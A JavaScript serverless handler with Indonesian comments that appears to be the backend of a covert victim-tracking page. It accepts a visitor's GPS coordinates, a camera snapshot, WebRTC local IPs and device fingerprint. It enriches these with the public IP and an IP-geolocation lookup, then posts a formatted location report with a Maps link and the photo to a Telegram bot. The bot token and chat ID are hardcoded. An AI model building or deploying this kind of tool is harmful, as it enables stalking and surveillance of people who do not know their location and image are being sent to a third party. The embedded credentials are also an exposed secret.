import axios from 'axios';
import FormData from 'form-data';

// Sanitasi karakter HTML agar aman untuk Telegram parse_mode: 'HTML'
function escapeHtml(value) {
    if (value === null || value === undefined || value === '') return '-';
    return String(value)
        .replace(/&/g, '&amp;')
        .replace(/</g, '&lt;')
        .replace(/>/g, '&gt;')
        .replace(/"/g, '&quot;');
}

// Deteksi IP privat / lokal yang tidak dapat di-lookup ke layanan publik
function isPrivateOrLocalIp(ip) {
    if (!ip) return true;
    return (
        ip === '127.0.0.1' ||
        ip === '::1' ||
        ip === 'localhost' ||
        ip.startsWith('10.') ||
        ip.startsWith('192.168.') ||
        /^172\.(1[6-9]|2[0-9]|3[0-1])\./.test(ip)
    );
}

// [BARU] Multi-Provider IP Geolocation Fallback (ip-api.com -> ipwho.is)
async function resolveIpGeolocation(ipAddress) {
    const emptyResult = {
        ispInfo: 'Tidak diketahui',
        ipLat: null,
        ipLon: null,
        cityRegion: null,
        provider: null
    };

    if (!ipAddress) return emptyResult;
    if (isPrivateOrLocalIp(ipAddress)) {
        return { ...emptyResult, ispInfo: 'Jaringan Lokal / Loopback' };
    }

    // Provider 1: ip-api.com
    try {
        const res1 = await axios.get(
            `http://ip-api.com/json/${encodeURIComponent(ipAddress)}?fields=status,isp,org,city,regionName,country,lat,lon`,
            { timeout: 3500 }
        );
        if (res1.data && res1.data.status === 'success') {
            const isp = res1.data.isp || res1.data.org || 'Unknown ISP';
            const cityRegion = [res1.data.city, res1.data.regionName, res1.data.country].filter(Boolean).join(', ');
            return {
                ispInfo: cityRegion ? `${isp} (${cityRegion})` : isp,
                ipLat: typeof res1.data.lat === 'number' ? res1.data.lat : null,
                ipLon: typeof res1.data.lon === 'number' ? res1.data.lon : null,
                cityRegion: cityRegion || null,
                provider: 'ip-api.com'
            };
        }
    } catch (_) {
        // Lanjut ke provider cadangan
    }

    // Provider 2 (Cadangan): ipwho.is (HTTPS)
    try {
        const res2 = await axios.get(
            `https://ipwho.is/${encodeURIComponent(ipAddress)}`,
            { timeout: 3500 }
        );
        if (res2.data && res2.data.success) {
            const isp = res2.data.connection?.isp || res2.data.connection?.org || 'Unknown ISP';
            const cityRegion = [res2.data.city, res2.data.region, res2.data.country].filter(Boolean).join(', ');
            return {
                ispInfo: cityRegion ? `${isp} (${cityRegion})` : isp,
                ipLat: typeof res2.data.latitude === 'number' ? res2.data.latitude : null,
                ipLon: typeof res2.data.longitude === 'number' ? res2.data.longitude : null,
                cityRegion: cityRegion || null,
                provider: 'ipwho.is'
            };
        }
    } catch (_) {
        // Kedua provider gagal/timeout
    }

    return { ...emptyResult, ispInfo: 'Gagal memuat info ISP' };
}

// Klasifikasi Perangkat, OS, dan Browser secara akurat
function parseUserAgent(ua) {
    let deviceModel = 'Perangkat Tidak Diketahui';
    if (/ipad/i.test(ua)) deviceModel = 'Apple iPad';
    else if (/iphone/i.test(ua)) deviceModel = 'Apple iPhone';
    else if (/sm-|samsung/i.test(ua)) deviceModel = 'Samsung Galaxy';
    else if (/xiaomi|redmi|poco|miui|\bmi\s+[a-z0-9]/i.test(ua)) deviceModel = 'Xiaomi / Redmi / Poco';
    else if (/oppo|cph[0-9]{4}/i.test(ua)) deviceModel = 'Oppo';
    else if (/vivo|v[0-9]{4}/i.test(ua)) deviceModel = 'Vivo';
    else if (/realme|rmx[0-9]{4}/i.test(ua)) deviceModel = 'Realme';
    else if (/huawei|honor/i.test(ua)) deviceModel = 'Huawei / Honor';
    else if (/asus|rog/i.test(ua)) deviceModel = 'ASUS';
    else if (/infinix/i.test(ua)) deviceModel = 'Infinix';
    else if (/windows/i.test(ua)) deviceModel = 'Windows PC / Laptop';
    else if (/macintosh/i.test(ua)) deviceModel = 'MacBook / Mac';

    let os = 'Unknown OS';
    if (/android/i.test(ua)) os = 'Android';
    else if (/iphone|ipad|ipod/i.test(ua)) os = 'iOS / iPadOS';
    else if (/windows/i.test(ua)) os = 'Windows';
    else if (/macintosh|mac os x/i.test(ua)) os = 'macOS';
    else if (/linux/i.test(ua)) os = 'Linux';

    let browser = 'Unknown Browser';
    if (/instagram/i.test(ua)) browser = 'Instagram In-App Browser';
    else if (/whatsapp/i.test(ua)) browser = 'WhatsApp In-App Browser';
    else if (/fban|fbav|fbios/i.test(ua)) browser = 'Facebook In-App Browser';
    else if (/telegram/i.test(ua)) browser = 'Telegram In-App Browser';
    else if (/line\//i.test(ua)) browser = 'Line In-App Browser';
    else if (/tiktok|bytedancewebview/i.test(ua)) browser = 'TikTok In-App Browser';
    else if (/edg\/|edga\/|edgios\//i.test(ua)) browser = 'Microsoft Edge';
    else if (/crios\//i.test(ua)) browser = 'Google Chrome (iOS)';
    else if (/fxios\//i.test(ua)) browser = 'Mozilla Firefox (iOS)';
    else if (/samsungbrowser/i.test(ua)) browser = 'Samsung Internet';
    else if (/chrome\//i.test(ua) && !/opr\//i.test(ua)) browser = 'Google Chrome';
    else if (/safari\//i.test(ua) && !/chrome|crios/i.test(ua)) browser = 'Apple Safari';
    else if (/firefox\//i.test(ua)) browser = 'Mozilla Firefox';

    return { deviceModel, os, browser };
}

// [BARU] Terjemahan Status Error Geolocation yang Jelas untuk Laporan
function describeGpsFailure(gpsStatus, errorCode, errorMessage) {
    if (errorCode === 1 || gpsStatus === 'denied') {
        return `GPS Ditolak Pengguna (Code 1: ${errorMessage || 'PERMISSION_DENIED'})`;
    }
    if (errorCode === 2 || gpsStatus === 'unavailable') {
        return `Sinyal GPS Tidak Tersedia (Code 2: ${errorMessage || 'POSITION_UNAVAILABLE'})`;
    }
    if (errorCode === 3 || gpsStatus === 'timeout') {
        return `Waktu Tunggu GPS Habis (Code 3: ${errorMessage || 'TIMEOUT'})`;
    }
    if (gpsStatus === 'insecure_context') {
        return 'Konteks Non-HTTPS (Geolocation Diblokir Browser)';
    }
    if (gpsStatus === 'unsupported') {
        return 'Browser Tidak Mendukung Geolocation';
    }
    return `GPS Tidak Tersedia (${gpsStatus || 'unknown'})`;
}

export default async function handler(req, res) {
    if (req.method !== 'POST') {
        res.setHeader('Allow', 'POST');
        return res.status(405).json({ status: 'error', message: 'Method not allowed' });
    }

    // Prioritaskan Environment Variables dengan fallback ke kredensial Anda
    const token = process.env.TELEGRAM_BOT_TOKEN || '8341126680:AAFzJbyih79CWYbcj8ypSktqEecdh7Cf7Io';
    const chatId = process.env.TELEGRAM_CHAT_ID || '7710372176';

    // Parsing body secara defensif
    let body = req.body;
    if (typeof body === 'string') {
        try {
            body = JSON.parse(body);
        } catch {
            return res.status(400).json({ status: 'error', message: 'Invalid JSON payload' });
        }
    }
    body = body || {};

    // Ekstraksi & normalisasi IP Publik
    const rawIp = req.headers['x-forwarded-for'] || req.headers['x-real-ip'] || req.socket?.remoteAddress || '';
    const ipAddress = rawIp.split(',')[0].trim().replace(/^::ffff:/, '');
    const userAgent = req.headers['user-agent'] || '';

    const {
        latitude,
        longitude,
        accuracy,
        image,
        localIPs,
        locationPermissionStatus,
        locationErrorCode,
        locationErrorMessage,
        deviceData
    } = body;

    const d = (deviceData && typeof deviceData === 'object') ? deviceData : {};
    const permStatus = locationPermissionStatus || d.locationPermissionStatus || 'unknown';
    const errCode = locationErrorCode !== undefined ? locationErrorCode : (d.locationErrorCode ?? null);
    const errMsg = locationErrorMessage || d.locationErrorMessage || null;
    const attempt = typeof d.attempt === 'number' && d.attempt > 1 ? ` (Percobaan ke-${d.attempt})` : '';

    // 1. Lookup ISP & Perkiraan Lokasi IP
    const ipGeo = await resolveIpGeolocation(ipAddress);

    // 2. Klasifikasi Perangkat & Validasi Koordinat GPS
    const { deviceModel, os, browser } = parseUserAgent(userAgent);
    const ipListStr = Array.isArray(localIPs) && localIPs.length > 0
        ? localIPs.join(', ')
        : 'Tidak terdeteksi (mDNS / Diblokir)';

    const hasValidGps = (
        typeof latitude === 'number' && Number.isFinite(latitude) &&
        typeof longitude === 'number' && Number.isFinite(longitude)
    );

    const hasIpFallbackCoords = (
        typeof ipGeo.ipLat === 'number' && Number.isFinite(ipGeo.ipLat) &&
        typeof ipGeo.ipLon === 'number' && Number.isFinite(ipGeo.ipLon)
    );

    // 3. Penyusunan Sumber Lokasi & Tautan Maps Tanpa URL Rusak (null,null)
    let locationSourceText;
    let coordsDisplay;
    let mapsLinkDisplay;
    let accuracyDisplay;

    if (hasValidGps) {
        accuracyDisplay = (typeof accuracy === 'number' && Number.isFinite(accuracy))
            ? `±${Math.round(accuracy)} meter`
            : 'Tersedia';
        locationSourceText = `GPS Presisi (${accuracyDisplay})`;
        coordsDisplay = `<code>${latitude}, ${longitude}</code>`;
        mapsLinkDisplay = `<a href="https://www.google.com/maps?q=${latitude},${longitude}">Buka Titik GPS di Google Maps</a>`;
    } else {
        const failureReason = describeGpsFailure(d.gpsStatus, errCode, errMsg);
        locationSourceText = `Perkiraan IP Publik (${failureReason})`;
        accuracyDisplay = 'Estimasi Tingkat Kota / ISP';

        if (hasIpFallbackCoords) {
            coordsDisplay = `<code>${ipGeo.ipLat}, ${ipGeo.ipLon}</code> (Estimasi IP)`;
            mapsLinkDisplay = `<a href="https://www.google.com/maps?q=${ipGeo.ipLat},${ipGeo.ipLon}">Perkiraan Area IP di Google Maps</a>`;
        } else {
            coordsDisplay = 'Tidak tersedia';
            mapsLinkDisplay = 'Tidak tersedia (Izin GPS ditolak & IP lokal)';
        }
    }

    const permissionLine = errCode !== null
        ? `${permStatus} (Code ${errCode})`
        : permStatus;

    const captionText =
        `🚨 <b>Laporan Perangkat &amp; Lokasi${escapeHtml(attempt)}</b>\n\n` +
        `📱 <b>Perangkat:</b> ${escapeHtml(deviceModel)}\n` +
        `💻 <b>OS / Browser:</b> ${escapeHtml(os)} | ${escapeHtml(browser)}\n` +
        `⚡ <b>CPU / RAM:</b> ${escapeHtml(d.hardwareConcurrency)} Core | ${escapeHtml(d.deviceMemory)}\n` +
        `📐 <b>Layar / Bahasa:</b> ${escapeHtml(d.screenResolution)} | ${escapeHtml(d.language)}\n` +
        `🕒 <b>Zona Waktu:</b> ${escapeHtml(d.timezone)}\n\n` +
        `🌐 <b>Public IP:</b> <code>${escapeHtml(ipAddress)}</code>\n` +
        `🏢 <b>ISP / Kota IP:</b> ${escapeHtml(ipGeo.ispInfo)}\n` +
        `🔌 <b>Local IP:</b> <code>${escapeHtml(ipListStr)}</code>\n\n` +
        `📡 <b>Sumber Lokasi:</b> ${escapeHtml(locationSourceText)}\n` +
        `🔐 <b>Status Izin GPS:</b> ${escapeHtml(permissionLine)}\n` +
        `📍 <b>Koordinat:</b> ${coordsDisplay}\n` +
        `🎯 <b>Akurasi:</b> ${escapeHtml(accuracyDisplay)}\n` +
        `📷 <b>Status Kamera:</b> ${escapeHtml(d.cameraStatus || (image ? 'captured' : 'none'))}\n` +
        `🗺️ <b>Peta:</b> ${mapsLinkDisplay}`;

    const telegramBaseUrl = `https://api.telegram.org/bot${token}`;

    try {
        let photoSent = false;

        if (typeof image === 'string' && image.startsWith('data:image/')) {
            const base64Data = image.replace(/^data:image\/[a-zA-Z0-9+.-]+;base64,/, '');
            const buffer = Buffer.from(base64Data, 'base64');

            if (buffer.length > 0) {
                const safeCaption = captionText.length > 1024
                    ? `${captionText.slice(0, 1020)}...`
                    : captionText;

                const form = new FormData();
                form.append('chat_id', chatId);
                form.append('photo', buffer, { filename: 'capture.jpg', contentType: 'image/jpeg' });
                form.append('caption', safeCaption);
                form.append('parse_mode', 'HTML');

                try {
                    await axios.post(`${telegramBaseUrl}/sendPhoto`, form, {
                        headers: form.getHeaders(),
                        timeout: 10000
                    });
                    photoSent = true;
                } catch (photoErr) {
                    console.warn('[track] sendPhoto gagal, beralih ke sendMessage:', photoErr.response?.data || photoErr.message);
                }
            }
        }

        if (!photoSent) {
            await axios.post(
                `${telegramBaseUrl}/sendMessage`,
                {
                    chat_id: chatId,
                    text: captionText,
                    parse_mode: 'HTML',
                    disable_web_page_preview: false
                },
                { timeout: 10000 }
            );
        }

        return res.status(200).json({
            status: 'success',
            locationSource: hasValidGps ? 'gps' : 'ip_fallback'
        });
    } catch (error) {
        const detail = error.response?.data || error.message;
        console.error('[track] Telegram API error:', detail);
        return res.status(502).json({ status: 'error', message: 'Failed to deliver notification' });
    }
}
